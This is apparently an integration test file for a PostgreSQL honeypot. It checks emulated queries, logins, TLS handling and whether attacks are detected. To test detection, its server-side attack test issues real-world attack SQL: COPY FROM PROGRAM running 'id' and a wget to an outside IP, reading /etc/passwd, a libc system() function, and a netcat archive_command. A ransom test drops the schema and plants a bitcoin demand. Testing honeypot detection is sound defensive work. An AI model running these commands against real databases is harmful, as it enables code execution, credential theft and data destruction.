import asyncio
from typing import Any

import psycopg
import pytest

from honeypot.telemetry.events import Event, EventType
from tests.integration.conftest import PluginStarter, RunningPlugin


async def connect(running: RunningPlugin, **options: Any) -> psycopg.AsyncConnection[Any]:
    options.setdefault("user", "postgres")
    options.setdefault("password", "password")
    options.setdefault("dbname", "shop")
    options.setdefault("sslmode", "disable")
    return await psycopg.AsyncConnection.connect(
        host="127.0.0.1", port=running.port(), connect_timeout=5, autocommit=True, **options
    )


async def fetch(
    connection: psycopg.AsyncConnection[Any], sql: str, parameters: Any = None
) -> list[tuple[Any, ...]]:
    cursor = await connection.execute(sql, parameters)
    return await cursor.fetchall() if cursor.description else []


async def sqlstate(connection: psycopg.AsyncConnection[Any], sql: str) -> str | None:
    with pytest.raises(psycopg.Error) as raised:
        await connection.execute(sql)
    return raised.value.sqlstate


def queries(running: RunningPlugin) -> list[Event]:
    return running.events(EventType.DATABASE_QUERY)


def findings(running: RunningPlugin) -> dict[str, Event]:
    return {event.data["rule_id"]: event for event in running.events(EventType.EXPLOIT_ATTEMPT)}


async def test_queries_and_data_kept_per_source(start_plugin: PluginStarter) -> None:
    running = await start_plugin("postgresql")
    connection = await connect(running, application_name="probe")
    try:
        assert connection.info.server_version == 130013
        assert connection.info.parameter_status("application_name") == "probe"
        (version,) = await fetch(connection, "SELECT version()")
        assert version[0].startswith("PostgreSQL 13.13 (Debian 13.13-1.pgdg110+1) on x86_64")
        rows = await fetch(
            connection,
            "SELECT c.first_name, o.total FROM customers c JOIN orders o "
            "ON o.customer_id = c.id WHERE o.total > 100",
        )
        assert [(name, float(total)) for name, total in rows] == [("Omar", 240.0)]
        inserted = await fetch(
            connection,
            "INSERT INTO customers (first_name, last_name, email) "
            "VALUES ('Ana', 'Silva', 'ana@example.com') RETURNING id",
        )
        assert inserted == [(5,)]
        assert await sqlstate(connection, "SELECT * FROM nosuch") == "42P01"
        assert await sqlstate(connection, "SELECT nosuch FROM users") == "42703"
        assert await sqlstate(connection, "SELEC 1") == "42601"
        assert await fetch(connection, "SHOW server_version") == [("13.13",)]
        tables = await fetch(
            connection,
            "SELECT table_name FROM information_schema.tables "
            "WHERE table_schema = 'public' ORDER BY 1",
        )
        assert tables == [("customers",), ("orders",), ("users",)]
    finally:
        await connection.close()
    second = await connect(running)
    try:
        assert await fetch(second, "SELECT first_name FROM customers WHERE id = %s", (5,)) == [
            ("Ana",)
        ]
    finally:
        await second.close()
    await running.flush()
    (identified, *_) = running.events(EventType.CLIENT_IDENTIFIED)
    assert identified.data["software"] == "probe"
    (insert,) = [event for event in queries(running) if event.data["operation"] == "INSERT"]
    assert insert.data["database"] == "shop"
    assert "database:write" in insert.tags
    (missing,) = [event for event in queries(running) if "nosuch FROM" in event.data["statement"]]
    assert missing.data["error"] == 'ERROR 42703: column "nosuch" does not exist'
    (selected,) = [event for event in queries(running) if "id = $1" in event.data["statement"]]
    assert selected.data["statement"].endswith("-- parameters: [5]")
    enumerated = {event.data["rule_id"] for event in running.events(EventType.SERVICE_ENUMERATED)}
    assert {"postgresql-schema-enumeration", "postgresql-server-information"} <= enumerated


@pytest.mark.parametrize("method", ["password", "md5", "scram-sha-256"])
async def test_logins(start_plugin: PluginStarter, method: str) -> None:
    running = await start_plugin("postgresql", {"auth_method": method})
    await (await connect(running, password="password")).close()
    unknown = "Zq8!unguessable"
    if method == "scram-sha-256":
        with pytest.raises(psycopg.OperationalError, match="password authentication failed"):
            await connect(running, password=unknown)
    else:
        await (await connect(running, password=unknown)).close()
    with pytest.raises(psycopg.OperationalError, match="password authentication failed"):
        await connect(running, user="admin", password="admin")
    with pytest.raises(psycopg.OperationalError, match='database "nosuch" does not exist'):
        await connect(running, dbname="nosuch")
    await running.flush()
    attempts = [
        (event.data["method"], event.data["username"], event.data["password"])
        for event in running.events(EventType.AUTHENTICATION_ATTEMPT)
    ]
    expected = unknown if method == "password" else None
    assert attempts == [
        (method, "postgres", "password"),
        (method, "postgres", expected),
        (method, "admin", "admin"),
        (method, "postgres", "password"),
    ]


async def test_created_roles_can_log_in(start_plugin: PluginStarter) -> None:
    running = await start_plugin("postgresql")
    connection = await connect(running)
    try:
        await connection.execute("CREATE USER bot WITH SUPERUSER PASSWORD 'botpass'")
        rows = await fetch(connection, "SELECT usename, usesuper FROM pg_user ORDER BY 1")
        assert rows == [("bot", True), ("postgres", True)]
    finally:
        await connection.close()
    bot = await connect(running, user="bot", password="botpass")
    try:
        assert await fetch(bot, "SELECT current_user") == [("bot",)]
    finally:
        await bot.close()
    with pytest.raises(psycopg.OperationalError):
        await connect(running, user="bot", password="wrong")
    await running.flush()
    assert findings(running)["postgresql-account-change"].data["category"] == "persistence"


async def test_server_side_attacks(start_plugin: PluginStarter) -> None:
    running = await start_plugin("postgresql")
    connection = await connect(running)
    try:
        await connection.execute("CREATE TABLE cmd_exec (cmd_output text)")
        await connection.execute("COPY cmd_exec FROM PROGRAM 'id'")
        assert await fetch(connection, "SELECT * FROM cmd_exec") == [
            ("uid=999(postgres) gid=999(postgres) groups=999(postgres),101(ssl-cert)",)
        ]
        with pytest.raises(psycopg.Error, match=r'program "wget http://198\.51\.100\.9/x" failed'):
            await connection.execute("COPY cmd_exec FROM PROGRAM 'wget http://198.51.100.9/x'")
        (passwd,) = await fetch(connection, "SELECT pg_read_file('/etc/passwd')")
        assert passwd[0].startswith("root:x:0:0:root:/root:/bin/bash\n")
        await connection.execute("COPY (SELECT 'hello') TO '/tmp/out.txt'")
        assert await fetch(connection, "SELECT pg_read_file('/tmp/out.txt')") == [("hello\n",)]
        assert await sqlstate(connection, "COPY (SELECT 1) TO '/etc/cron.d/x'") == "42501"
        library = (
            "CREATE FUNCTION system(cstring) RETURNS int "
            "AS '/lib/x86_64-linux-gnu/libc.so.6', 'system' LANGUAGE c STRICT"
        )
        assert await sqlstate(connection, library) == "XX000"
        assert await sqlstate(connection, "CREATE EXTENSION plpython3u") == "58P01"
        await connection.execute("ALTER SYSTEM SET archive_command = 'nc 198.51.100.9 9'")
        (configuration,) = await fetch(connection, "SELECT pg_read_file('postgresql.auto.conf')")
        assert "archive_command = 'nc 198.51.100.9 9'" in configuration[0]
    finally:
        await connection.close()
    await running.flush()
    found = findings(running)
    assert found["postgresql-command-execution"].data["category"] == "code_execution"
    assert found["postgresql-file-read"].data["category"] == "file_read"
    assert found["postgresql-file-write"].data["category"] == "file_write"
    assert found["postgresql-user-defined-function"].data["category"] == "code_execution"
    assert found["postgresql-configuration-change"].data["category"] == "configuration_tampering"
    (copy,) = [event for event in queries(running) if "PROGRAM 'id'" in event.data["statement"]]
    assert "database:execution" in copy.tags


async def test_transactions_and_copy(start_plugin: PluginStarter) -> None:
    running = await start_plugin("postgresql")
    connection = await connect(running)
    try:
        await connection.execute("BEGIN")
        assert await sqlstate(connection, "SELECT nope") == "42703"
        assert await sqlstate(connection, "SELECT 1") == "25P02"
        await connection.execute("ROLLBACK")
        assert await fetch(connection, "SELECT 1") == [(1,)]
        await connection.execute("CREATE TABLE notes (id serial, body text)")
        cursor = connection.cursor()
        async with cursor.copy("COPY notes (body) FROM STDIN") as copy:
            await copy.write_row(["first"])
            await copy.write_row(["second"])
        assert cursor.statusmessage == "COPY 2"
        async with cursor.copy("COPY notes TO STDOUT") as copy:
            lines = [bytes(data) async for data in copy]
        assert lines == [b"1\tfirst\n", b"2\tsecond\n"]
        assert await fetch(connection, "VALUES (1, 'a'), (2, 'b')") == [(1, "a"), (2, "b")]
        assert await fetch(
            connection, "WITH t AS (SELECT id FROM notes WHERE id > 1) SELECT * FROM t"
        ) == [(2,)]
    finally:
        await connection.close()
    await running.flush()
    (copied,) = [event for event in queries(running) if "FROM STDIN" in event.data["statement"]]
    assert copied.data["statement"].endswith("first\nsecond\n")


async def test_ransom_attack_is_recorded(start_plugin: PluginStarter) -> None:
    running = await start_plugin("postgresql")
    connection = await connect(running)
    try:
        await connection.execute("DROP SCHEMA public CASCADE")
        await connection.execute("CREATE SCHEMA public")
        await connection.execute("CREATE TABLE readme (message text)")
        await connection.execute(
            "INSERT INTO readme VALUES ('All your data is backed up. Send 0.01 BTC to "
            "bc1qxy2kgdygjrsqtzq2n0yrf2493p83kkfjhx0wlh to recover it')"
        )
        tables = await fetch(
            connection, "SELECT tablename FROM pg_tables WHERE schemaname = 'public'"
        )
        assert tables == [("readme",)]
    finally:
        await connection.close()
    await running.flush()
    assert findings(running)["database-ransom-note"].data["confidence"] == "high"
    (drop,) = [event for event in queries(running) if event.data["operation"] == "DROP SCHEMA"]
    assert "database:destruction" in drop.tags


async def test_tls_and_another_protocol(start_plugin: PluginStarter) -> None:
    running = await start_plugin("postgresql")
    connection = await connect(running, sslmode="require")
    try:
        assert connection.pgconn.ssl_in_use
        assert await fetch(connection, "SHOW ssl") == [("on",)]
    finally:
        await connection.close()
    reader, writer = await asyncio.open_connection("127.0.0.1", running.port())
    try:
        writer.write(b"GET / HTTP/1.1\r\nHost: db\r\n\r\n")
        await writer.drain()
        reply = await asyncio.wait_for(reader.read(4096), 5)
    finally:
        writer.close()
        await writer.wait_closed()
    assert reply == b""
    await running.flush()
    (violation,) = running.events(EventType.PROTOCOL_VIOLATION)
    assert violation.data["reason"] == "postgresql_protocol_error"
    assert violation.data["detail"] == "GET / HTTP/1.1"
